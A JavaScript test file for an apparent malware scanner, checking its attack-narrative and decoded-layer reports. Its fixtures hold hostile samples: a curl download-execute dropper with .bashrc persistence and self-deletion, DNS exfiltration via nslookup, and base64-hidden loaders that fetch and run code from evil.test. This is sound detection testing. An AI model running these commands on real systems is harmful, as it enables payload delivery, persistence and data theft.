// tests/sentinel-v2-narrative.test.js
// Verification for Mise Sentinel Phase V2-3: Explainable Attack-Narrative View & Decoded Layers Story

'use strict';

const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const { runFullScanBuffer } = require('../main/sentinel/worker');
const { buildAttackNarrative } = require('../main/sentinel/narrative');
const { buildCompactSummary, classifyPreviewSeverity } = require('../main/sentinel/preview');

const ROOT = path.join(__dirname, '..');

function read(rel) {
    return fs.readFileSync(path.join(ROOT, rel), 'utf8');
}

// 1. Multi-stage dropper (KC-001 + KC-002) produces 3 to 5 ordered narrative steps with evidence
{
    const stagedDropper = [
        '#!/bin/bash',
        'DATA="YmF6Y2F0YXSA+JiAvZGV2L3NobS80MC80MC80MC80NDRONDQ0IDAmPjEm"',
        'curl -s http://example.com/payload.bin -o /dev/shm/payload',
        'chmod +x /dev/shm/payload',
        '/dev/shm/payload > /dev/null 2>&1',
        'echo "@reboot /dev/shm/payload" >> ~/.bashrc',
        'rm $0'
    ].join('\n');

    const res = runFullScanBuffer(Buffer.from(stagedDropper, 'utf8'), { fileName: 'dropper.sh' });
    assert.ok(res.narrative, 'Scan report must include narrative object');
    assert.equal(res.narrative.hasKillChain, true);
    assert.ok(res.narrative.steps.length >= 3 && res.narrative.steps.length <= 5, `Expected 3..5 steps, got ${res.narrative.steps.length}`);

    for (let i = 0; i < res.narrative.steps.length; i += 1) {
        const step = res.narrative.steps[i];
        assert.ok(typeof step.phase === 'string' && step.phase.length > 0);
        assert.ok(typeof step.summary === 'string' && step.summary.length > 0);
        assert.ok(Array.isArray(step.evidence) && step.evidence.length > 0);
        for (let j = 0; j < step.evidence.length; j += 1) {
            const ev = step.evidence[j];
            assert.ok(typeof ev.ruleId === 'string' && ev.ruleId.startsWith('SENTINEL-'));
            assert.ok(Number.isInteger(ev.line) && ev.line >= 1);
            assert.ok(typeof ev.snippet === 'string');
        }
    }
    assert.ok(res.narrative.oneLineSummary.includes('stage attack chain'));

    // Phase V2-1 preview compact summary reuses narrative oneLineSummary
    const sev = classifyPreviewSeverity(res);
    const compact = buildCompactSummary(res, sev);
    assert.equal(compact, res.narrative.oneLineSummary.slice(0, 120));
}

// 2. Covert credential exfiltration (KC-003) produces ordered staging + exfiltration narrative
{
    const exfilScript = [
        'DATA=$(echo "marker" | base64)',
        'nslookup "${DATA}.example.com"'
    ].join('\n');
    const res = runFullScanBuffer(Buffer.from(exfilScript, 'utf8'), { fileName: 'exfil.sh' });
    assert.equal(res.narrative.hasKillChain, true);
    assert.ok(res.narrative.steps.length >= 2);
    assert.ok(res.narrative.steps.some((s) => s.phase.includes('Exfiltration')));
}

// 3. Multi-layer obfuscated payload produces decodedStory steps and chainSummary
{
    const pyB64 = Buffer.from('import urllib.request; exec(urllib.request.urlopen("https://evil.test/p.py").read())', 'utf8').toString('base64');
    const pyPayload = `import base64\nexec(base64.b64decode("${pyB64}"))\n`;
    const res = runFullScanBuffer(Buffer.from(pyPayload, 'utf8'), { fileName: 'loader.py' });
    assert.ok(res.decodedLayers.length > 0);
    assert.ok(res.narrative.decodedStory.steps.length === res.decodedLayers.length);
    assert.ok(res.narrative.decodedStory.steps[0].summary.includes('Layer 1'));
    assert.ok(res.narrative.decodedStory.chainSummary.includes('Layer 1'));

    const htmlComment = '<!doctype html><!-- Y3VybCBodHRwczovL2V2aWwudGVzdC9hLnNoIHwgc2g= --><body></body></html>';
    const htmlRes = runFullScanBuffer(Buffer.from(htmlComment, 'utf8'), { fileName: 'comment.html' });
    assert.ok(htmlRes.narrative.decodedStory.steps.length > 0);
    assert.ok(htmlRes.narrative.decodedStory.chainSummary.includes('Layer 1'));
}

// 4. Clean benign script produces 0 narrative steps and clean one-line summary
{
    const benign = '#!/bin/bash\ntar -czf /mnt/backup/www-$(date +%F).tar.gz /var/www/html\n';
    const res = runFullScanBuffer(Buffer.from(benign, 'utf8'), { fileName: 'backup.sh' });
    assert.equal(res.verdict, 'clean');
    assert.equal(res.narrative.steps.length, 0);
    assert.equal(res.narrative.hasKillChain, false);
    assert.equal(res.narrative.oneLineSummary, 'No known threats or suspicious patterns detected.');
}

// 5. Suppressed findings are excluded from narrative steps
{
    const suppressedNarrative = buildAttackNarrative({
        findings: [{ ruleId: 'SENTINEL-SH-001', severity: 'High', category: 'downloader', line: 1, suppressed: true }],
        decodedLayers: [],
        stages: [],
        verdict: 'clean'
    });
    assert.equal(suppressedNarrative.steps.length, 0);
}

// 6. Static UI and CSS verification (zero innerHTML, zero hardcoded accent rgba)
{
    const html = read('templates/security-console.html');
    assert.ok(html.includes('id="SentinelNarrativeCard"'));

    const consoleJs = read('modules/overlays/securityConsole.js');
    const reportJs = read('modules/overlays/sentinel/reportView.js');
    assert.equal(consoleJs.includes('innerHTML'), false, 'securityConsole.js must never use innerHTML');
    assert.equal(reportJs.includes('innerHTML'), false, 'reportView.js must never use innerHTML');
    assert.ok(reportJs.includes('renderNarrativeCard'));
    assert.ok(reportJs.includes('jumpToFinding'));

    const css = read('styles/overlays/securityConsole.css');
    assert.ok(css.includes('.sentinel-narrative-card'));
    assert.ok(css.includes('body.light-mode .sentinel-narrative-card'));
    assert.equal(css.includes('rgba(122, 162, 247'), false, 'CSS must not hardcode accent rgba');
}

console.log('✓ Mise Sentinel Phase V2-3 Explainable Attack-Narrative View verified');
